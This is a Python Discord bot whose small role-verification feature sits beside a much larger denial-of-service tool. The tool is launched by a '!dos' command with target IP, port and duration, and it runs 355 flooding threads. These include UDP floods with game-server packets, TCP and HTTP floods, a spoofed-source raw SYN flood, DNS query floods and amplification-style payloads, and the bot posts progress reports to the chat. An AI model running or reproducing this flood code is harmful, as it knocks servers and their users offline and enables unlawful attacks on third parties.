import os
import sys
import json
import time
import codecs
import random
import socket
import asyncio
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer

import discord
from discord.ext import commands

try:
    from dotenv import load_dotenv
    load_dotenv()
except ImportError:
    pass

TOKEN = os.getenv("TOKEN")
PORT = int(os.getenv("PORT", "8000"))
CONFIG_FILE = os.path.join(os.path.dirname(__file__), "config.json")
HIJAU = 0x2ecc71
MERAH = 0xe74c3c

def load_config():
    if os.path.exists(CONFIG_FILE):
        with open(CONFIG_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    return {}

def save_config(data):
    with open(CONFIG_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)

def make_embed(teks, warna):
    return discord.Embed(description=teks, color=warna)

# ============ DDoS PAYLOADS ============
Pacotes = [
    codecs.decode("53414d5090d91d4d611e700a465b00", "hex_codec"),
    codecs.decode("53414d509538e1a9611e63", "hex_codec"),
    codecs.decode("53414d509538e1a9611e69", "hex_codec"),
    codecs.decode("53414d509538e1a9611e72", "hex_codec"),
    codecs.decode("081e62da", "hex_codec"),
    codecs.decode("081e77da", "hex_codec"),
    codecs.decode("081e4dda", "hex_codec"),
    codecs.decode("021efd40", "hex_codec"),
    codecs.decode("081e7eda", "hex_codec"),
]

AMP_PAYLOADS = {
    "dns": codecs.decode("0000000000000000000000000000000000000000000000000000000000000000", "hex_codec"),
    "ntp": codecs.decode("e30004fa00000000000100000000000000000000000000000000000000000000000000000000000000000000000000000000000000", "hex_codec"),
    "memcached": codecs.decode("00000000000000010000000000000000", "hex_codec"),
    "ssdp": codecs.decode("4d2d534541524348202a20485454502f312e310d0a484f53543a203233392e3235352e3235352e3235303a313930300d0a4d414e3a2022737364703a646973636f766572220d0a4d583a20330d0a53543a2075726e3a736368656d61732d75706e702d6f72673a6465766963653a496e7465726e6574476174657761794465766963653a310d0a0d0a", "hex_codec"),
    "chargen": codecs.decode("7b224445425547223a22454e41424c4544227d", "hex_codec"),
}

# ============ STATE ============
dos_running = False
dos_abort = False
dos_stats = {
    "udp": 0, "udp_err": 0,
    "tcp": 0, "tcp_err": 0,
    "amp": 0, "amp_err": 0,
    "http": 0, "http_err": 0,
    "raw_syn": 0, "raw_err": 0,
    "dns_resp": 0, "dns_err": 0,
}
dos_start_time = 0
dos_end_time = 0
dos_ip = ""
dos_port = 0

# ============ CORE FLOOD WORKERS ============

def udp_flood():
    global dos_stats
    while dos_running and not dos_abort and time.time() < dos_end_time:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.settimeout(0.5)
            msg = Pacotes[random.randrange(0, 3)]
            sock.sendto(msg, (dos_ip, dos_port))
            dos_stats["udp"] += 1

            if dos_port == 7777:
                sock.sendto(Pacotes[5], (dos_ip, dos_port))
            elif dos_port == 7796:
                sock.sendto(Pacotes[4], (dos_ip, dos_port))
            elif dos_port == 7771:
                sock.sendto(Pacotes[6], (dos_ip, dos_port))
            elif dos_port == 7784:
                sock.sendto(Pacotes[7], (dos_ip, dos_port))
            elif dos_port == 1111:
                sock.sendto(Pacotes[8], (dos_ip, dos_port))
            sock.close()
        except OSError:
            dos_stats["udp_err"] += 1
        except Exception:
            pass

def tcp_flood(target_port=None):
    global dos_stats
    port = target_port or dos_port
    while dos_running and not dos_abort and time.time() < dos_end_time:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2.0)
            sock.connect((dos_ip, port))
            dos_stats["tcp"] += 1
            sock.send(b"A" * 1024)
            time.sleep(0.05)
            sock.close()
        except OSError:
            dos_stats["tcp_err"] += 1
        except Exception:
            pass

def amp_flood(idx):
    global dos_stats
    keys = list(AMP_PAYLOADS.keys())
    while dos_running and not dos_abort and time.time() < dos_end_time:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.settimeout(0.5)
            msg = AMP_PAYLOADS[keys[idx % len(keys)]]
            sock.sendto(msg, (dos_ip, dos_port))
            dos_stats["amp"] += 1
            sock.close()
        except OSError:
            dos_stats["amp_err"] += 1
        except Exception:
            pass

# ============ HTTP / L7 FLOOD ============
def http_flood():
    global dos_stats
    paths = ["/", "/api", "/login", "/.env", "/admin", "/phpmyadmin", "/wp-admin", "/server-status"]
    user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15",
        "curl/8.4.0",
        "python-requests/2.31.0",
    ]
    while dos_running and not dos_abort and time.time() < dos_end_time:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2.0)
            sock.connect((dos_ip, 80))
            path = random.choice(paths)
            ua = random.choice(user_agents)
            req = (
                f"GET {path} HTTP/1.1\r\n"
                f"Host: {dos_ip}\r\n"
                f"User-Agent: {ua}\r\n"
                f"Accept: */*\r\n"
                f"Connection: keep-alive\r\n"
                f"Cache-Control: no-cache\r\n\r\n"
            )
            sock.send(req.encode())
            dos_stats["http"] += 1
            sock.recv(4096)
            sock.close()
        except OSError:
            dos_stats["http_err"] += 1
        except Exception:
            pass

# ============ RAW SOCKET SYN FLOOD (butuh root / CAP_NET_RAW) ============
def raw_syn_flood():
    global dos_stats
    try:
        # Cek apakah bisa buka raw socket (butuh root di Android/Linux)
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    except PermissionError:
        print("[RAW] Permission denied - butuh root. Skip raw SYN flood.")
        return
    except OSError as e:
        print(f"[RAW] Gagal buka raw socket: {e}")
        return

    def checksum(data):
        if len(data) % 2:
            data += b'\x00'
        s = 0
        for i in range(0, len(data), 2):
            s += (data[i] << 8) + data[i + 1]
        s = (s >> 16) + (s & 0xffff)
        s += s >> 16
        return ~s & 0xffff

    while dos_running and not dos_abort and time.time() < dos_end_time:
        try:
            # Random source IP (spoofed)
            src_ip = f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"
            src_port = random.randint(1024, 65535)
            seq = random.randint(1, 0xFFFFFFFF)

            # IP header
            ip_ver_ihl = 0x45
            ip_tos = 0
            ip_total_len = 40  # 20 IP + 20 TCP
            ip_id = random.randint(0, 65535)
            ip_flags_offset = 0
            ip_ttl = 64
            ip_protocol = 6
            src_ip_int = int.from_bytes(socket.inet_aton(src_ip), "big")
            dst_ip_int = int.from_bytes(socket.inet_aton(dos_ip), "big")

            ip_header = (
                bytes([ip_ver_ihl, ip_tos]) +
                ip_total_len.to_bytes(2, "big") +
                ip_id.to_bytes(2, "big") +
                ip_flags_offset.to_bytes(2, "big") +
                bytes([ip_ttl, ip_protocol]) +
                (0).to_bytes(2, "big") +
                src_ip_int.to_bytes(4, "big") +
                dst_ip_int.to_bytes(4, "big")
            )
            ip_csum = checksum(ip_header)
            ip_header = ip_header[:10] + ip_csum.to_bytes(2, "big") + ip_header[12:]

            # TCP header
            src_port_b = src_port.to_bytes(2, "big")
            dst_port_b = dos_port.to_bytes(2, "big")
            seq_b = seq.to_bytes(4, "big")
            ack_b = (0).to_bytes(4, "big")
            data_offset = (5 << 4)
            flags = 0x02  # SYN
            window = 65535
            tcp_header = (
                src_port_b + dst_port_b + seq_b + ack_b +
                bytes([data_offset, flags]) +
                window.to_bytes(2, "big") +
                (0).to_bytes(2, "big") +
                (0).to_bytes(2, "big")
            )

            # Pseudo header for checksum
            pseudo = (
                src_ip_int.to_bytes(4, "big") +
                dst_ip_int.to_bytes(4, "big") +
                bytes([0, 6]) +
                (20).to_bytes(2, "big")
            )
            tcp_csum = checksum(pseudo + tcp_header)
            tcp_header = tcp_header[:16] + tcp_csum.to_bytes(2, "big") + tcp_header[18:]

            packet = ip_header + tcp_header
            s.sendto(packet, (dos_ip, 0))
            dos_stats["raw_syn"] += 1
        except OSError:
            dos_stats["raw_err"] += 1
        except Exception:
            pass

# ============ DNS QUERY FLOOD (untuk server DNS) ============
def dns_flood():
    global dos_stats
    # DNS query packet (standard query, type A)
    qname = b"\x06google\x03com\x00"
    header = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
    question = qname + b"\x00\x01\x00\x01"
    dns_packet = header + question

    while dos_running and not dos_abort and time.time() < dos_end_time:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.settimeout(0.3)
            sock.sendto(dns_packet, (dos_ip, 53))
            dos_stats["dns_resp"] += 1
            sock.close()
        except OSError:
            dos_stats["dns_err"] += 1
        except Exception:
            pass

# ============ START / STOP ============
def start_dos(ip, port, duration_minutes, on_progress, on_finish, loop):
    global dos_running, dos_abort, dos_stats, dos_start_time, dos_end_time, dos_ip, dos_port
    if dos_running:
        return None
    dos_running = True
    dos_abort = False
    dos_stats = {
        "udp": 0, "udp_err": 0, "tcp": 0, "tcp_err": 0, "amp": 0, "amp_err": 0,
        "http": 0, "http_err": 0, "raw_syn": 0, "raw_err": 0, "dns_resp": 0, "dns_err": 0,
    }
    dos_start_time = time.time()
    dos_end_time = dos_start_time + duration_minutes * 60
    dos_ip = ip
    dos_port = port

    # ===== 100 UDP SA-MP (asli) =====
    for _ in range(100):
        threading.Thread(target=udp_flood, daemon=True).start()

    # ===== 100 TCP SYN =====
    for _ in range(100):
        threading.Thread(target=tcp_flood, daemon=True).start()

    # ===== 50 Amplification =====
    for i in range(50):
        threading.Thread(target=amp_flood, args=(i,), daemon=True).start()

    # ===== 50 HTTP L7 flood (ke port 80) =====
    for _ in range(50):
        threading.Thread(target=http_flood, daemon=True).start()

    # ===== 10 RAW SYN (spoofed IP, butuh root) =====
    for _ in range(10):
        threading.Thread(target=raw_syn_flood, daemon=True).start()

    # ===== 20 DNS query flood (ke port 53) =====
    for _ in range(20):
        threading.Thread(target=dns_flood, daemon=True).start()

    # ===== Alt-port TCP brute (25) =====
    alt_ports = [80, 443, 22, 23, 53, 8080, 3306, 445, 3389, 5900]
    for i in range(25):
        threading.Thread(target=tcp_flood, args=(alt_ports[i % len(alt_ports)],), daemon=True).start()

    # Total: 100 + 100 + 50 + 50 + 10 + 20 + 25 = 355 thread

    async def progress_loop():
        while dos_running and not dos_abort and time.time() < dos_end_time:
            await asyncio.sleep(30)
            if dos_running and not dos_abort:
                elapsed = time.time() - dos_start_time
                remaining = max(0, dos_end_time - time.time())
                await on_progress(dos_stats, elapsed, remaining)

    async def finish_loop():
        while dos_running and not dos_abort and time.time() < dos_end_time:
            await asyncio.sleep(1)
        if dos_running and not dos_abort:
            dos_running = False
            await on_finish(dos_stats, time.time() - dos_start_time)

    asyncio.run_coroutine_threadsafe(progress_loop(), loop)
    asyncio.run_coroutine_threadsafe(finish_loop(), loop)
    return True

# ============ BOT ============
intents = discord.Intents.default()
intents.guilds = True
intents.guild_members = True
intents.guild_messages = True
intents.message_content = True

bot = commands.Bot(command_prefix="!", intents=intents)

@bot.event
async def on_ready():
    print(f"Logged in as {bot.user} (ID: {bot.user.id})")
    print(f"Connected to {len(bot.guilds)} server(s)")
    await bot.change_presence(activity=discord.Activity(type=discord.ActivityType.playing, name="verifikasi Role "))

# ============ VERIFY BUTTON ============
@bot.event
async def on_interaction(interaction: discord.Interaction):
    if interaction.type != discord.InteractionType.component:
        return
    if interaction.data.get("custom_id") != "verify_button":
        return
    if not interaction.guild:
        return
    try:
        await interaction.response.defer(ephemeral=True)
        guild = interaction.guild
        member = interaction.user

        async def dm(emb):
            try:
                await member.send(embed=emb)
                await interaction.delete_original_response()
            except Exception:
                await interaction.edit_original_response(embed=emb)

        role_id = load_config().get(str(guild.id))
        if not role_id:
            return await dm(make_embed("❌ Role verifikasi belum diatur. Minta admin Untuk men set up Role`.", MERAH))

        role = guild.get_role(int(role_id))
        if not role:
            return await dm(make_embed("❌ Role tidak ditemukan di server. Minta admin jalankan `!setup @role` ulang.", MERAH))

        if role in member.roles:
            return await dm(make_embed("✅ Kamu sudah MENDAPATKAN ROLE", HIJAU))

        try:
            await member.add_roles(role, reason="Verifikasi tombol")
        except Exception:
            return await dm(make_embed("❌ Bot tidak punya izin untuk memberikan role. Pastikan posisi role bot lebih tinggi dari role yang dituju.", MERAH))

        berhasil = make_embed(f"Halo {member.mention}, kamu berhasil diverifikasi di **{guild.name}**!\n\nRole **{role.name}** telah diberikan. Selamat bergabung! 🎉", HIJAU)
        berhasil.title = "✅ Verifikasi Berhasil!"
        berhasil.set_footer(text=guild.name)
        if guild.icon:
            berhasil.set_thumbnail(url=guild.icon.url)
        await dm(berhasil)
        print(f"Verified: {member} ({member.id}) → {role.name} ({role.id})")
    except Exception as e:
        print("Gagal verifikasi:", e)

# ============ !setup @role ============
@bot.command(name="setup")
async def setup_cmd(ctx, *, teks: str = ""):
    if not ctx.author.guild_permissions.administrator:
        msg = await ctx.send("❌ Kamu tidak punya izin untuk perintah ini.")
        await asyncio.sleep(5)
        await msg.delete()
        return

    if not teks:
        msg = await ctx.send("❌ Cara pakai: `!setup @role` — mention role yang ingin diberikan saat verifikasi.")
        await asyncio.sleep(8)
        await msg.delete()
        return

    role = None
    if teks.startswith("<@&") and teks.endswith(">"):
        try:
            role = ctx.guild.get_role(int(teks[3:-1]))
        except ValueError:
            pass
    else:
        role = discord.utils.get(ctx.guild.roles, name=teks)

    if not role:
        msg = await ctx.send("❌ Role tidak ditemukan. Pastikan kamu mention rolenya langsung, contoh: `!setup @Member`")
        await asyncio.sleep(8)
        await msg.delete()
        return

    config = load_config()
    config[str(ctx.guild.id)] = role.id
    save_config(config)

    panel = make_embed(
        f"Selamat datang di **{ctx.guild.name}**!\n\nTekan tombol di bawah untuk memverifikasi diri kamu dan akan MENDAPATKAN ROLE",
        HIJAU
    )
    panel.title = "🔒 Verifikasi ROLE"
    panel.set_footer(text=f"{ctx.guild.name} • Sistem Verifikasi ©SANZZLUA")
    if ctx.guild.icon:
        panel.set_thumbnail(url=ctx.guild.icon.url)

    tombol = discord.ui.View()
    tombol.add_item(discord.ui.Button(label="✅ Verifikasi", style=discord.ButtonStyle.success, custom_id="verify_button"))

    try:
        await ctx.message.delete()
    except Exception:
        print("Tidak bisa hapus pesan (butuh izin Manage Messages)")
    await ctx.send(embed=panel, view=tombol)

# ============ !dos ============
@bot.command(name="dos")
async def dos_cmd(ctx, ip: str = "", port: str = "", waktu: str = ""):
    if not ctx.author.guild_permissions.administrator:
        return await ctx.reply("❌ Kamu tidak punya izin untuk perintah ini.")
    if dos_running:
        return await ctx.reply("⚠️ DDoS sedang berjalan. Ketik `!dosstop` buat stop.")

    if not ip or not port or not waktu:
        return await ctx.reply("❌ Cara pakai: `!dos [ip] [port] [waktu_menit]`\nContoh: `!dos 64.235.37.34 7003 60` (60 menit)")

    try:
        port_num = int(port)
        waktu_num = int(waktu)
    except ValueError:
        return await ctx.reply("❌ Port dan waktu harus angka.")

    if port_num < 1 or port_num > 65535:
        return await ctx.reply("❌ Port harus 1-65535.")
    if waktu_num < 1 or waktu_num > 600:
        return await ctx.reply("❌ Waktu harus 1-600 menit (maks 10 jam).")

    status_msg = await ctx.reply(
        f"🚀 **DDoS ULTRA-BRUTAL V2 dimulai!**\n"
        f"🎯 Target: `{ip}:{port_num}`\n"
        f"⏱️ Waktu: **{waktu_num} menit**\n"
        f"⚡ Vektor: UDP (100) + TCP SYN (100) + Amp (50) + HTTP L7 (50) + RAW SYN (10) + DNS (20) + Alt-Port (25)\n"
        f"📊 Total: **355 threads** parallel\n"
        f"🔧 Multi-vector: SA-MP packet + TCP SYN + Amp + HTTP L7 + spoofed RAW SYN + DNS query\n"
        f"⏳ Update progress tiap 30 detik..."
    )

    async def on_progress(stats, elapsed, remaining):
        elapsed_min = elapsed / 60
        remain_min = remaining / 60
        total = stats['udp'] + stats['tcp'] + stats['amp'] + stats['http'] + stats['raw_syn'] + stats['dns_resp']
        try:
            await status_msg.edit(content=(
                f"🚀 **DDoS ULTRA-BRUTAL V2 - PROGRESS**\n"
                f"🎯 Target: `{ip}:{port_num}`\n"
                f"⏱️ Elapsed: {elapsed_min:.1f}m / Remaining: {remain_min:.1f}m\n"
                f"📤 UDP: {stats['udp']:,} (err {stats['udp_err']})\n"
                f"📤 TCP: {stats['tcp']:,} (err {stats['tcp_err']})\n"
                f"📤 AMP: {stats['amp']:,} (err {stats['amp_err']})\n"
                f"📤 HTTP: {stats['http']:,} (err {stats['http_err']})\n"
                f"📤 RAW SYN: {stats['raw_syn']:,} (err {stats['raw_err']})\n"
                f"📤 DNS: {stats['dns_resp']:,} (err {stats['dns_err']})\n"
                f"📊 Total: **{total:,}** packets\n"
                f"⏳ Use `!dosstop` to stop."
            ))
        except Exception:
            pass

    async def on_finish(stats, duration):
        dur_min = duration / 60
        total = stats['udp'] + stats['tcp'] + stats['amp'] + stats['http'] + stats['raw_syn'] + stats['dns_resp']
        try:
            await status_msg.edit(content=(
                f"✅ **DDoS SELESAI**\n"
                f"🎯 Target: `{ip}:{port_num}`\n"
                f"⏱️ Durasi: {dur_min:.1f} menit\n\n"
                f"**📊 STATS:**\n"
                f"UDP: {stats['udp']:,} sent | {stats['udp_err']} err\n"
                f"TCP: {stats['tcp']:,} sent | {stats['tcp_err']} err\n"
                f"Amp: {stats['amp']:,} sent | {stats['amp_err']} err\n"
                f"HTTP: {stats['http']:,} sent | {stats['http_err']} err\n"
                f"RAW SYN: {stats['raw_syn']:,} sent | {stats['raw_err']} err\n"
                f"DNS: {stats['dns_resp']:,} sent | {stats['dns_err']} err\n"
                f"**Total: {total:,} packets**"
            ))
        except Exception:
            pass

    start_dos(ip, port_num, waktu_num, on_progress, on_finish, asyncio.get_event_loop())

# ============ !dosstop ============
@bot.command(name="dosstop")
async def dosstop_cmd(ctx):
    global dos_running, dos_abort
    if not ctx.author.guild_permissions.administrator:
        return await ctx.reply("❌ Kamu tidak punya izin.")
    if not dos_running:
        return await ctx.reply("⚠️ Tidak ada DDoS yang sedang berjalan.")
    dos_abort = True
    dos_running = False
    return await ctx.reply("🛑 DDoS dihentikan.")

# ============ HEALTH SERVER ============
class HealthHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/" or self.path == "/healthz":
            total = (dos_stats["udp"] + dos_stats["tcp"] + dos_stats["amp"] +
                     dos_stats["http"] + dos_stats["raw_syn"] + dos_stats["dns_resp"])
            status = "RUNNING" if dos_running else "idle"
            body = f"OK | DDoS: {status} | sent: {total}"
            self.send_response(200)
            self.end_headers()
            self.wfile.write(body.encode())
        else:
            self.send_response(404)
            self.end_headers()
            self.wfile.write(b"Not found")

    def log_message(self, format, *args):
        pass

def run_health_server():
    server = HTTPServer(("0.0.0.0", PORT), HealthHandler)
    print(f"Health server running on port {PORT}")
    server.serve_forever()

if __name__ == "__main__":
    threading.Thread(target=run_health_server, daemon=True).start()
    bot.run(TOKEN)
